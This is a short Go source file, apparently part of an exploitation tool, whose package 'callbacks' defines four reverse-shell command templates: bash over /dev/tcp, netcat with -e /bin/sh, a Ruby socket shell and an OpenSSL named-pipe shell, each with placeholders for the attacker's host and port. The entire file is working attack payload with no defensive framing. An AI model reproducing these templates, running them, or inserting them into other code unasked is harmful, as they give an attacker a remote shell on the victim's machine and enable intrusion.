package callbacks

const (
	BashCallback    = `bash -c 'bash &> /dev/tcp/%s/%d <&1'`
	NetcatCallback  = `nc %s %d -e /bin/sh`
	RubyCallback    = `ruby -rsocket -e'f=TCPSocket.open("%s",%d).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`
	OpenSSLCallback = `cd /tmp; mknod %s p; sh -i < %s 2>&1 | openssl s_client -quiet -connect %s:%d > %s; rm %s;`
)
